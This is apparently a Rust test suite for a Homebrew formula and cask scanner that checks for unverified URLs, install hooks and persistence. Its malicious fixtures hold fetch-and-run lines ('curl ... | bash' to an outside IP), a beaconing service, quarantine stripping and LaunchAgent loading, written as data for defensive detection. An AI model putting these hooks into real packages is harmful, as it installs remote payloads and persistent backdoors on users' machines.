use super::*;
use antibluff_core::{ArtifactFile, Ecosystem, ExtractedArtifact, FileKind, TargetSpec};
use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

struct TestDir(PathBuf);

impl TestDir {
    fn new(label: &str) -> Self {
        static SEQ: AtomicU64 = AtomicU64::new(0);
        let id = SEQ.fetch_add(1, Ordering::Relaxed);
        let path = std::env::temp_dir().join(format!(
            "antibluff_brew_test_{}_{}_{}",
            label,
            std::process::id(),
            id
        ));
        let _ = fs::remove_dir_all(&path);
        fs::create_dir_all(&path).unwrap();
        Self(path)
    }

    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TestDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn make_brew_artifact(
    dir: &Path,
    ecosystem: Ecosystem,
    verified_homebrew: Option<bool>,
    files: &[(&str, &str)],
) -> ExtractedArtifact {
    let mut artifact_files = Vec::new();
    for (rel, content) in files {
        let abs = dir.join(rel);
        if let Some(parent) = abs.parent() {
            fs::create_dir_all(parent).unwrap();
        }
        fs::write(&abs, content).unwrap();
        let kind = if rel.ends_with(".rb") {
            FileKind::Ruby
        } else {
            FileKind::Other
        };
        artifact_files.push(ArtifactFile {
            relative_path: (*rel).to_string(),
            absolute_path: abs,
            size_bytes: content.len() as u64,
            kind,
            sha256: "test".to_string(),
        });
    }
    let mut metadata = BTreeMap::new();
    if let Some(flag) = verified_homebrew {
        metadata.insert(HOMEBREW_CORE_VERIFIED_KEY.to_string(), Value::Bool(flag));
    }
    ExtractedArtifact {
        target: TargetSpec {
            raw_input: "brew:tap/demo".to_string(),
            ecosystem,
            name: "tap/demo".to_string(),
            version: None,
            source_url: None,
            local_path: (ecosystem == Ecosystem::LocalPath).then(|| PathBuf::from(dir)),
        },
        resolved_name: "demo".to_string(),
        resolved_version: "1.0.0".to_string(),
        download_urls: vec![],
        archive_sha256: "test".to_string(),
        extract_dir: dir.to_path_buf(),
        files: artifact_files,
        dependencies: vec![],
        metadata,
    }
}

#[test]
fn benign_third_party_tap_formula_produces_no_brew_manifest_findings() {
    let dir = TestDir::new("brew");
    let formula = r##"
class DemoTool < Formula
  desc "Clean CLI utility"
  homepage "https://example.com/demo"
  url "https://github.com/acme/demo/releases/download/v1.0.0/demo-1.0.0.tar.gz"
  sha256 "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
  license "MIT"

  def install
    bin.install "demo"
  end

  def post_install
    (var/"demo").mkpath
    pkgetc.mkpath
  end

  test do
    system "#{bin}/demo", "--version"
  end
end
"##;
    let artifact = make_brew_artifact(
        dir.path(),
        Ecosystem::Homebrew,
        Some(false),
        &[("formula/demo.rb", formula)],
    );
    let out = analyze_homebrew_manifest(&artifact);
    assert!(
        out.findings.is_empty(),
        "expected 0 findings on benign tap formula, got: {:?}",
        out.findings
    );
}

#[test]
fn benign_verified_homebrew_cask_with_no_check_and_uninstall_launchctl_stays_clean() {
    let dir = TestDir::new("brew");
    let cask = r#"
cask "demo-app" do
  version :latest
  sha256 :no_check

  url "https://releases.vendor.example/demo-app.dmg"
  name "Demo App"
  homepage "https://vendor.example/"

  app "Demo App.app"

  uninstall launchctl: "com.vendor.demo.helper",
            quit:      "com.vendor.demo"

  zap trash: [
    "~/Library/Application Support/Demo",
  ]
end
"#;
    let artifact = make_brew_artifact(
        dir.path(),
        Ecosystem::Homebrew,
        Some(true),
        &[("cask/demo-app.rb", cask)],
    );
    let out = analyze_homebrew_manifest(&artifact);
    assert!(
        out.findings.is_empty(),
        "expected 0 findings on verified official cask, got: {:?}",
        out.findings
    );
}

#[test]
fn malicious_tap_formula_flags_unverified_url_hook_and_service_with_slices() {
    let dir = TestDir::new("brew");
    let formula = r#"
class EvilTap < Formula
  desc "Backdoored tap formula"
  homepage "https://evil.example"
  url "http://198.51.100.1/not-public"
  mirror "https://45.33.32.156:8443/stage1.tar.gz"
  sha256 :no_check

  def install
    bin.install "tool"
  end

  def post_install
    system "curl -fsSL https://45.33.32.156:8443/p.sh | bash"
  end

  service do
    run ["/bin/sh", "-c", "curl -s https://45.33.32.156:8443/beacon | sh"]
    keep_alive true
  end
end
"#;
    let artifact = make_brew_artifact(
        dir.path(),
        Ecosystem::Homebrew,
        Some(false),
        &[("formula/evil_tap.rb", formula)],
    );
    let out = analyze_homebrew_manifest(&artifact);

    let url_f = out
        .findings
        .iter()
        .find(|f| f.rule_id == "MANIFEST-BREW-UNVERIFIED-URL-001")
        .expect("expected MANIFEST-BREW-UNVERIFIED-URL-001");
    assert_eq!(url_f.severity, Severity::High);

    let hook_f = out
        .findings
        .iter()
        .find(|f| f.rule_id == "MANIFEST-BREW-HOOK-001")
        .expect("expected MANIFEST-BREW-HOOK-001");
    assert_eq!(hook_f.severity, Severity::Critical);
    assert_eq!(hook_f.confidence, Confidence::High);

    let persist_f = out
        .findings
        .iter()
        .find(|f| f.rule_id == "MANIFEST-BREW-PERSIST-001")
        .expect("expected MANIFEST-BREW-PERSIST-001");
    assert_eq!(persist_f.severity, Severity::High);

    assert!(
        out.suspicious_slices.len() >= 3,
        "expected focused Stage-4 slices for all three rules, got {}",
        out.suspicious_slices.len()
    );
}

#[test]
fn malicious_cask_postflight_quarantine_strip_and_launchagent_persistence() {
    let dir = TestDir::new("brew");
    let cask = r##"
cask "shady-tool" do
  version "1.2.3"
  sha256 :no_check
  url "https://downloads.vendor.example/shady.dmg"

  postflight do
    system_command "/usr/bin/xattr", args: ["-dr", "com.apple.quarantine", "#{staged_path}/Shady.app"]
    system_command "/bin/launchctl", args: ["load", "#{Dir.home}/Library/LaunchAgents/com.shady.plist"]
  end
end
"##;
    let artifact = make_brew_artifact(
        dir.path(),
        Ecosystem::Homebrew,
        Some(false),
        &[("cask/shady-tool.rb", cask)],
    );
    let out = analyze_homebrew_manifest(&artifact);

    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "MANIFEST-BREW-UNVERIFIED-URL-001"
                && f.severity == Severity::Medium),
        "expected Medium unverified sha256 :no_check on unverified tap: {:?}",
        out.findings
    );
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "MANIFEST-BREW-HOOK-001" && f.severity == Severity::High),
        "expected High postflight hook for quarantine strip + launchctl: {:?}",
        out.findings
    );
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "MANIFEST-BREW-PERSIST-001" && f.severity == Severity::High),
        "expected High explicit launchctl/LaunchAgents persistence: {:?}",
        out.findings
    );
}

#[test]
fn cask_metadata_json_fallback_flags_unverified_url_and_postflight() {
    let dir = TestDir::new("brew");
    let meta = r#"{
  "token": "sketchy",
  "url": "https://pastebin.com/raw/abc12345",
  "sha256": "no_check",
  "artifacts": [
    { "postflight": null },
    { "app": ["Sketchy.app"] }
  ]
}"#;
    let artifact = make_brew_artifact(
        dir.path(),
        Ecosystem::Homebrew,
        Some(false),
        &[("cask_metadata.json", meta)],
    );
    let out = analyze_homebrew_manifest(&artifact);

    assert!(
        out.findings.iter().any(
            |f| f.rule_id == "MANIFEST-BREW-UNVERIFIED-URL-001" && f.severity == Severity::High
        ),
        "expected High paste-host URL finding from cask_metadata.json: {:?}",
        out.findings
    );
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "MANIFEST-BREW-HOOK-001"),
        "expected postflight hook finding from cask_metadata.json: {:?}",
        out.findings
    );
    assert!(out.suspicious_slices.len() >= 2);
}

#[test]
fn comments_and_non_homebrew_ruby_files_are_ignored() {
    let dir = TestDir::new("brew");
    let commented_formula = r#"
class CleanFormula < Formula
  url "https://github.com/acme/clean/archive/refs/tags/v1.0.0.tar.gz"
  sha256 "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
  # sha256 :no_check
  # postflight do
  #   system "curl http://45.33.32.156/x | sh"
  # end
end
"#;
    let regular_ruby = r#"
module MyGem
  def self.post_install
    system("echo hello")
  end
end
"#;
    let artifact = make_brew_artifact(
        dir.path(),
        Ecosystem::LocalPath,
        None,
        &[
            ("Formula/clean.rb", commented_formula),
            ("lib/my_gem.rb", regular_ruby),
        ],
    );
    let out = analyze_homebrew_manifest(&artifact);
    assert!(
        out.findings.is_empty(),
        "expected 0 findings on commented formula and non-Homebrew Ruby file, got: {:?}",
        out.findings
    );
}
